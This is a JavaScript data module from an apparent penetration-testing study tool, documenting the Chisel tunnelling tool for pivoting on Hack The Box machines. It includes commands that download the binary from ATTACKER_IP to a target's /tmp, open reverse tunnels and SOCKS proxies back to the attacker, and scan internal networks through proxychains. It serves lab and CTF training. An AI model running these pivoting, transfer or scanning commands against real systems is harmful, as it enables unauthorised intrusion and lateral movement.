// NullPath Tool — Chisel (Tier 1 Depth Upgrade)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'chisel', name: 'Chisel', category: ToolCategory.PIVOTING, tier: ToolTier.TIER_1,
  platforms: ['Linux', 'Windows'], website: 'https://github.com/jpillora/chisel', github: 'https://github.com/jpillora/chisel',
  attackPhases: [AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'TCP/UDP tunnel over HTTP — pivoting through firewalls.',
    longDescription: 'Chisel creates TCP/UDP tunnels transported over HTTP, secured via SSH. It\'s a single binary that acts as both client and server. Essential for pivoting into internal networks when only HTTP is allowed outbound. Replaced SSH tunneling as the preferred pivoting tool on HTB.',
    keyCapabilities: [
      'Forward and reverse port forwarding', 'SOCKS5 proxy support', 'Single static binary (no dependencies)',
      'HTTP transport (firewall-friendly)', 'Built-in SSH encryption', 'Cross-platform (Linux, Windows, macOS)',
    ],
  },
  installation: {
    methods: [
      { platform: 'Download', command: 'wget https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64.gz && gunzip chisel_*.gz && chmod +x chisel_*', notes: 'Latest release' },
      { platform: 'Go', command: 'go install github.com/jpillora/chisel@latest', notes: 'From source' },
    ],
    verifyCommand: './chisel -h',
    requiredPrivileges: 'None (unless binding to privileged ports)',
  },
  coreConcepts: [
    { name: 'Architecture', items: [
      { flag: 'server', name: 'Server Mode', description: 'Runs on your attack machine, listens for client connections', difficulty: Difficulty.BEGINNER },
      { flag: 'client', name: 'Client Mode', description: 'Runs on the target, connects back to your server', difficulty: Difficulty.BEGINNER },
      { flag: '--reverse', name: 'Reverse Mode', description: 'Allow clients to open reverse tunnels (server flag)', difficulty: Difficulty.BEGINNER },
    ]},
    { name: 'Tunnel Syntax', items: [
      { flag: 'LOCAL:REMOTE', name: 'Forward Tunnel', description: 'Forward local port to remote: 8080:10.0.0.1:80', difficulty: Difficulty.BEGINNER },
      { flag: 'R:LOCAL:REMOTE', name: 'Reverse Tunnel', description: 'Reverse: expose remote port on your machine', difficulty: Difficulty.BEGINNER },
      { flag: 'R:socks', name: 'SOCKS Proxy', description: 'Create a SOCKS5 proxy through the tunnel', difficulty: Difficulty.INTERMEDIATE },
    ]},
  ],
  beginnerUsage: [
    { title: 'Reverse Port Forward (Most Common)', command: '# Attacker (server):\nchisel server -p 8000 --reverse\n\n# Target (client):\n./chisel client ATTACKER_IP:8000 R:9090:127.0.0.1:9090', explanation: 'Exposes the target\'s localhost:9090 on your machine at port 9090. Use this when the target has internal services not reachable from outside.', nextStep: 'Access http://localhost:9090 on your machine to reach the internal service.' },
    { title: 'Forward Port Forward', command: '# Attacker (server):\nchisel server -p 8000\n\n# Target (client):\n./chisel client ATTACKER_IP:8000 8080:10.0.0.5:80', explanation: 'Routes target\'s traffic: any request to target:8080 goes to 10.0.0.5:80 on the internal network.' },
  ],
  intermediateUsage: [
    { title: 'SOCKS5 Proxy (Full Pivot)', command: '# Attacker:\nchisel server -p 8000 --reverse\n\n# Target:\n./chisel client ATTACKER_IP:8000 R:1080:socks', explanation: 'Creates a SOCKS5 proxy on your port 1080 through the target. Route ALL traffic through the target to scan the internal network.', tips: ['Use with proxychains: edit /etc/proxychains4.conf → socks5 127.0.0.1 1080', 'Then: proxychains nmap -sT -p- 10.0.0.0/24'] },
    { title: 'Multiple Tunnels', command: './chisel client ATTACKER_IP:8000 R:8080:127.0.0.1:8080 R:3306:127.0.0.1:3306 R:5432:10.0.0.5:5432', explanation: 'One client can open multiple tunnels simultaneously.' },
  ],
  advancedUsage: [
    { title: 'Double Pivot', command: '# First hop: Target1 → Attacker\n./chisel client ATTACKER_IP:8000 R:1080:socks\n\n# Second hop: Target2 → Target1\n# On Target2:\n./chisel client TARGET1_IP:9000 R:2080:socks', explanation: 'Pivot through two machines to reach deeper networks.', caveats: ['Each hop adds latency', 'SOCKS chain: proxychains with two socks5 entries'] },
  ],
  htbRecipes: [
    { name: 'Access Internal Web App', frequency: HTBFrequency.COMMON, difficulty: Difficulty.BEGINNER, commands: [
      { step: 1, command: 'chisel server -p 9000 --reverse', description: 'Start chisel server on attacker' },
      { step: 2, command: 'wget ATTACKER_IP:8080/chisel -O /tmp/chisel && chmod +x /tmp/chisel', description: 'Transfer chisel to target' },
      { step: 3, command: '/tmp/chisel client ATTACKER_IP:9000 R:8080:127.0.0.1:8080', description: 'Tunnel internal port back to attacker' },
    ], seenIn: ['HTB machines with internal-only web services'] },
    { name: 'Full Internal Network Scan via SOCKS', frequency: HTBFrequency.OCCASIONAL, difficulty: Difficulty.INTERMEDIATE, commands: [
      { step: 1, command: 'chisel server -p 9000 --reverse', description: 'Start server' },
      { step: 2, command: './chisel client ATTACKER_IP:9000 R:1080:socks', description: 'SOCKS proxy through target' },
      { step: 3, command: 'proxychains nmap -sT -Pn -p 22,80,445,3389 10.0.0.0/24', description: 'Scan internal network through proxy' },
    ], seenIn: ['HTB Medium/Hard with internal networks'] },
  ],
  commonMistakes: [
    { mistake: 'Forgetting --reverse on server', why: 'Without --reverse, clients can\'t open reverse tunnels.', fix: 'Always start server with: chisel server -p PORT --reverse' },
    { mistake: 'Not transferring the correct binary architecture', why: 'x86 binary won\'t run on ARM, Linux binary won\'t run on Windows.', fix: 'Check target arch: uname -m. Download matching release.' },
    { mistake: 'Using SYN scan through SOCKS', why: 'SOCKS5 only supports TCP. -sS (SYN) uses raw sockets.', fix: 'Use -sT (TCP connect) scan with proxychains. Never -sS.' },
  ],
  seeAlso: { tools: ['ligolo-ng', 'socat', 'ssh', 'netcat'], technologies: [], externalLinks: [{ name: 'Chisel Wiki', url: 'https://github.com/jpillora/chisel/wiki' }] },
};
